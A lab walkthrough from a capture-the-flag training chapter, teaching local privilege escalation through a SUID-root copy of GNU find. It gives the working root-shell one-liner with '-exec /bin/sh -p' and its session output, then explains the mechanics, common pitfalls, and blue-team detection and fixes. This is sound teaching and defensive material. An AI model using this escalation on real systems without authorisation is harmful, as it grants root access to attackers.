# C01 · Station A — GTFOBins: SUID `find`

> Chapter 01 "Set & Forget" · Station A · Difficulty ★☆☆☆
> Host: `hollow-fileproc-01`  ·  Foothold: `labuser1 : password123`
> Target binary: `/usr/local/bin/suid-find` (mode `4755`, owner `root`)

This is the gentlest station in the chapter and the one that teaches the most. You will meet the SUID bit, the `-exec` action, the shell's silent privilege-drop, and the single flag (`-p`) that keeps your win. Work the box from the [[Chapter-01-Overview]] first; this page is the deep classroom walkthrough.

---

## 1. Mission brief (in-world)

> `OPERATOR` — You're on `hollow-fileproc-01` as `labuser1`. Admins have been hot-fixing problems on this file-processing box with `chmod` for years and never reverting those fixes. Intel says a SUID-root copy of a very familiar enumeration tool is sitting in `/usr/local/bin/` where it does not belong. Walk it to a root shell and read `/root/flag.txt`. — BlackReef Command

---

## 2. Recon

Your first command on any Linux foothold enumerates SUID binaries. There is one canonical one-liner:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Every flag matters — do not skip reading them:

| Token | Meaning |
|---|---|
| `/` | Start the search at the filesystem root. `find` needs a starting path; without one it errors. |
| `-perm -4000` | Match files whose mode bits **include** `4000` (the SUID bit). The leading `-` on `-4000` means "at least these bits set, don't care about the rest." Writing `-perm 4000` (no dash) would match *only* files whose entire mode is exactly `4000` — almost nothing. |
| `-type f` | Regular files only. Without this you get device nodes, sockets, and symlinks you don't want. |
| `2>/dev/null` | Redirect stderr to the bit bucket. As `labuser1` you can't descend into every directory on the box; without this you drown in `Permission denied` noise. Note it's `2>` not `>`, and the ordering matters — `2>/dev/null` goes **after** the command. |

Expected output on this box (abbreviated to the interesting lines):

```text
/usr/bin/su
/usr/bin/mount
/usr/bin/umount
/usr/bin/sudo
/usr/bin/chfn
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/gpasswd
/usr/bin/passwd
/usr/local/bin/suid-find
/usr/local/bin/suid-python
/usr/local/bin/logstats
/usr/local/bin/logreader
/usr/local/bin/report
```

Rule of thumb: entries under `/usr/bin` that match stock Ubuntu are normal; entries under `/usr/local/bin` are custom and deserve a second look. All five Station binaries live under `/usr/local/bin/`. Zoom in on today's target:

```bash
ls -l /usr/local/bin/suid-find
```

Expected output:

```text
-rwsr-xr-x 1 root root 331712 Jan 15 12:00 /usr/local/bin/suid-find
```

Decode the mode string character by character — this is the entire lesson of the chapter:

| Position | Char | Meaning |
|:---:|:---:|---|
| 1 | `-` | regular file (not `d` for dir, not `l` for symlink) |
| 2 | `r` | owner can **read** |
| 3 | `w` | owner can **write** |
| 4 | `s` | SUID bit **and** owner-execute bit — this is the money character |
| 5 | `r` | group can read |
| 6 | `-` | group cannot write |
| 7 | `x` | group can execute |
| 8 | `r` | world can read |
| 9 | `-` | world cannot write |
| 10 | `x` | world can execute |

Lowercase `s` in position 4 means SUID **is set** and owner-execute **is also set** — i.e., the binary is runnable AND switches euid on exec. Capital `S` (`-rwSr-xr-x`) would mean SUID set but owner-execute cleared — a bricked binary, not an exploit. Owner is `root`, so the euid the kernel will grant is `0`.

Confirm it is in fact GNU `find`, not something custom-named to look like `find`:

```bash
file /usr/local/bin/suid-find
```

```text
/usr/local/bin/suid-find: ELF 64-bit LSB pie executable, x86-64, dynamically linked, ...
```

```bash
md5sum /usr/local/bin/suid-find /usr/bin/find
```

```text
5f5a... /usr/local/bin/suid-find
5f5a... /usr/bin/find
```

Identical hashes — `suid-find` is a byte-for-byte copy of GNU `find`, as the Dockerfile does `cp /usr/bin/find /usr/local/bin/suid-find && chmod 4755 ...`. Everything GNU `find` can do, this copy can do — as root.

---

## 3. The flaw (one sentence)

`/usr/local/bin/suid-find` is a SUID-root copy of GNU `find`, whose `-exec` action runs any command — any command run by a SUID-root process starts life with `euid=0`.

---

## 4. The exploit

The entire payload is a single line. Run it as `labuser1`:

```bash
/usr/local/bin/suid-find . -exec /bin/sh -p \; -quit
```

Expected session:

```text
labuser1@hollow-fileproc-01:~$ /usr/local/bin/suid-find . -exec /bin/sh -p \; -quit
# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) groups=1001(labuser1)
# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
#
```

Walk the command token by token:

| Token | Role | Why |
|---|---|---|
| `/usr/local/bin/suid-find` | The SUID binary | Absolute path. In this station it doesn't have to be — `suid-find` is in PATH — but privileged commands should always be run by absolute path during exploitation so you don't accidentally shadow yourself with `cd`. |
| `.` | Starting path for the search | `find` requires at least one path argument. `.` is cheap, always exists, and guarantees at least one match (the directory itself). |
| `-exec` | Action: run a command on every match | `-exec CMD ARGS \;` is the general form. Everything between `-exec` and the terminator is the command to run. |
| `/bin/sh` | The command `find` will launch | Spawning a shell is the standard "cash in SUID" move. |
| `-p` | Flag passed to `/bin/sh`, **not** to `find` | Keeps the shell's effective UID at `0` instead of resetting it to the real UID. **This is the flag that makes the exploit work** — see §5. |
| `\;` | End-of-`-exec` marker | `find`'s `-exec` reads tokens until it sees a literal `;`. Your outer shell would eat an unquoted `;` as a statement separator, so you escape (`\;`) or quote (`';'`). Both are equivalent. |
| `-quit` | Action: stop after the first match | Without `-quit`, `find` keeps walking after your shell returns and may invoke `-exec` again on more matches. `-quit` is polite and prevents a stack of orphan shells. |

Two confidence cues in the session above: the prompt changed from `$` to `#`, and `id` reported `euid=0(root)`. Trust `id`, not the prompt — `dash` does not change the prompt by UID, so a dash-style root shell can still print `$`. Always verify with `id`.

---

## 5. Why it works (the mechanic)

Two pieces fit together:

1. **The SUID bit tells the kernel to swap euid on exec.** When you `execve("/usr/local/bin/suid-find", ...)`, the kernel looks at the file's mode. Mode `04755` has bit `S_ISUID` set. The kernel starts the new process with `euid` equal to the **file owner** (`root`, UID `0`), while `ruid` stays as the caller (`labuser1`, UID `1001`). `find` from this point onward runs with `euid=0` — anything it does, it does as root.
2. **The shell normally undoes that.** Modern `/bin/sh` detects the `euid != ruid` mismatch at startup and, as a defensive default, resets `euid` back to `ruid` so that programs that accidentally invoke `system(...)` from a privileged context don't hand out root shells. `-p` (privileged mode) disables that reset. The shell keeps `euid=0` and reads from your keyboard as root.

From `sh(1)`: *"the effective user id is set to the real user id if the -p option is not supplied at startup"*. Everything in this station hinges on that single sentence.

The chain, as a timeline:

| Time | Who | What |
|:---:|---|---|
| T=0 | `labuser1` | Shell calls `execve("/usr/local/bin/suid-find", ["suid-find", ".", "-exec", "/bin/sh", "-p", ";", "-quit"], envp)` |
| T=0 | kernel | Reads file mode `04755`; sets `euid=0` on the new process; clears `AT_SECURE` protections' effects on the binary itself |
| T=1 | `find` (euid=0) | Parses args; begins walking `.`; the directory itself is the first match |
| T=1 | `find` (euid=0) | First match satisfies `-exec` → `fork()` the child |
| T=2 | child (euid=0) | `execve("/bin/sh", ["sh", "-p"], envp)` |
| T=2 | `/bin/sh` (euid=0) | Startup sees `-p`; **skips** the `euid = ruid` reset step |
| T=3 | `/bin/sh` (euid=0) | Prints prompt, reads stdin — this is your root shell |
| T=3 | `find` | After child exits (or alongside), hits `-quit` and `_exit(0)` |
| T=4 | you | `id` → `euid=0(root)`; `cat /root/flag.txt` → `R2R{...}` |

The whole pattern in one sentence: **a SUID-root binary is root's code; `-exec` lets you choose the code; `-p` keeps the privilege.**

---

## 6. Pitfalls

Six real-reader traps. Each of these has sent operators down a rabbit hole convinced the lab is broken.

1. **Forgetting `-p` on `/bin/sh`.** Running `-exec /bin/sh \;` gives you a shell whose startup code resets `euid` back to `1001`. `id` will report `uid=1001(labuser1) euid=1001(labuser1)` — no root. Beginners stop here, assume "the SUID didn't work," and move on. The SUID did work; the shell dropped it.
2. **Trying `LD_PRELOAD` first.** `LD_PRELOAD=./evil.so /usr/local/bin/suid-find` silently does nothing — glibc sets `AT_SECURE=1` when loading a SUID binary, which tells the dynamic loader to ignore `LD_PRELOAD`, `LD_LIBRARY_PATH`, and friends from the untrusted environment. The `LD_PRELOAD` trick is for **non-SUID** targets. (The writable-RPATH cousin that *does* defeat `AT_SECURE` lives in [[C01-Station-E-Shared-Object-Hijack]].)
3. **Unquoted `;`.** `/usr/local/bin/suid-find . -exec /bin/sh -p ; -quit` lets the outer shell parse `;` as a statement terminator. `find` then runs **without** an `-exec` body (syntax error or silent no-op depending on `find` version), and your shell tries to run `-quit` as a separate command. Fix: `\;` (escape) or `';'` (quote).
4. **Omitting `-quit`.** Not fatal, just noisy: when you exit the first shell, `find` resumes walking and calls `-exec` again on the next match, handing you a second shell, and so on. You'll eventually `exit` your way back to `labuser1`, but you may also find stray shells attached to your tty.
5. **Mistaking `S` for `s` in `ls -l`.** `-rwSr-xr-x` is SUID-set-but-not-executable — a config mistake, not an exploit. The binary cannot be launched at all. Always check for lowercase `s` in position 4.
6. **Stale shells from another station.** If you've been working Stations B–E and still have a backgrounded root shell, your "exploit worked!" might just be that leftover. Always: `exit` back down to `labuser1`, confirm with `whoami`, then re-run the exploit cleanly. This is the single most common false positive in the chapter.

---

## 7. Blue-team: detect

Everything the attacker uses to **find** this bug is also what the defender uses to **catch** it. Start with the full SUID inventory:

```bash
find / -xdev -perm -4000 -type f 2>/dev/null
```

| Flag | Why |
|---|---|
| `-xdev` | Don't cross filesystem boundaries. Skips `/proc`, `/sys`, `/run`, bind-mounts — all noise. |
| `-perm -4000` | SUID bit present. |
| `-type f` | Regular files only. |
| `2>/dev/null` | Suppress permission-denied noise. |

Diff that against a known-good baseline you captured right after the host was built:

```bash
find / -xdev -perm -4000 -type f 2>/dev/null | sort > /var/tmp/suid.now
diff /etc/baseline/suid.allowed /var/tmp/suid.now
```

Anything on the "now" side that isn't on the "allowed" side is a finding. For this specific attack — a SUID binary in `/usr/local/bin/` that is a byte-for-byte copy of a system tool — compare hashes:

```bash
find /usr/local/bin -perm -4000 -type f 2>/dev/null | while read f; do
  h1=$(sha256sum "$f" | awk '{print $1}')
  name=$(basename "$f")
  # strip conventional "suid-" prefix if present
  sys="/usr/bin/${name#suid-}"
  [ -f "$sys" ] || sys="/usr/bin/$name"
  [ -f "$sys" ] || continue
  h2=$(sha256sum "$sys" | awk '{print $1}')
  [ "$h1" = "$h2" ] && echo "SUID CLONE: $f == $sys"
done
```

Every flag in that one-liner earns its keep:
- `while read f` pipes one path per iteration
- `sha256sum | awk '{print $1}'` keeps just the hash column
- `${name#suid-}` strips a leading `suid-` prefix (the convention the chapter uses) so `suid-find` resolves back to `/usr/bin/find`

A matching hash means someone `cp`'d a system tool and flipped on the SUID bit — the Station A pattern. Report, revoke, revert.

Auditd can turn this into a real-time alarm. Add to `/etc/audit/rules.d/99-suid.rules`:

```text
# Alert on any execve of the suspect binary
-a exit,always -F arch=b64 -S execve -F path=/usr/local/bin/suid-find -k suid_find_exec
# Alert whenever a UID>=1000 account invokes setuid() successfully
-a exit,always -F arch=b64 -S setuid -F auid>=1000 -F auid!=unset -k setuid_user
```

Reload with `augenrules --load`, then `ausearch -k suid_find_exec` will show every run.

---

## 8. Blue-team: fix

The binary should not exist on this host. Two acceptable fixes; pick one:

**Option A — strip the bit, keep the file:**

```bash
chmod u-s /usr/local/bin/suid-find
ls -l /usr/local/bin/suid-find
# -rwxr-xr-x 1 root root 331712 Jan 15 12:00 /usr/local/bin/suid-find
```

The `u-s` syntax means "from user permissions, remove the setuid bit." Lowercase `s` in position 4 is gone; execute remains for everyone. The copy is now harmless — it's just a redundant `find`.

**Option B — remove the copy entirely (preferred):**

```bash
rm /usr/local/bin/suid-find
```

There is no legitimate reason for a second copy of `find` to live in `/usr/local/bin/`. Delete it and point users at `/usr/bin/find`.

Confirm the stock `find` was not tampered with:

```bash
chown root:root /usr/bin/find
chmod 755 /usr/bin/find
dpkg -V findutils   # verify package integrity against the installed manifest
```

Structural fixes, so this doesn't come back:

- Mount user-writable filesystems with `nosuid` in `/etc/fstab` — a planted SUID binary on `/home` or `/tmp` becomes inert on remount:
  ```text
  /dev/vdX  /home  ext4  defaults,nosuid,nodev  0 2
  /dev/vdY  /tmp   ext4  defaults,nosuid,nodev,noexec  0 2
  ```
- Policy: **never** SUID a general-purpose tool (`find`, `vim`, `awk`, `tar`, `cp`, `nmap`, any interpreter). If a privileged task needs elevation, write a tiny C wrapper that does exactly one thing with hard-coded arguments, or add a `sudo` rule naming the exact command.
- Commit the SUID allowlist (`/etc/baseline/suid.allowed`) to configuration management and alert on drift.

---

## 9. What you learned

- **A SUID root binary is root's code every time it runs.** Your win is to influence what that code does. Here the lever is `-exec`; in [[C01-Station-C-PATH-Hijack]] it's `$PATH`; in [[C01-Station-D-Command-Injection]] it's a string argument; in [[C01-Station-E-Shared-Object-Hijack]] it's a library. Same pattern, different lever.
- **"Known-tool SUID" is its own bug class with a public cheat sheet.** [GTFOBins](https://gtfobins.github.io) lists the one-liner for `find`, `vim`, `awk`, `tar`, `less`, `nmap`, and dozens more. The interpreter cousin is [[C01-Station-B-GTFOBins-python]].
- **Shells drop privileges silently by default.** `-p` is the lever that keeps the privilege. Operators who forget it convince themselves the SUID didn't work. See the [[Glossary]] on `euid` vs `ruid`.
- **Enumeration beats guessing.** `find / -perm -4000 -type f 2>/dev/null` is the first command on any Linux foothold. The defender's job is the same command on a schedule, diff'd against a baseline — see [[SUID-Privesc-Reference]] and [[Blue-Team-Playbook]].
- **The non-SUID cousin is cron.** [[Chapter-02-Overview]] lets you influence root's code via files a root cron job runs instead of files that carry the SUID bit. Different trigger, same mental model.

Move on to [[C01-Station-B-GTFOBins-python]] — one twist: the binary is an interpreter, and *any* code you type is root's.
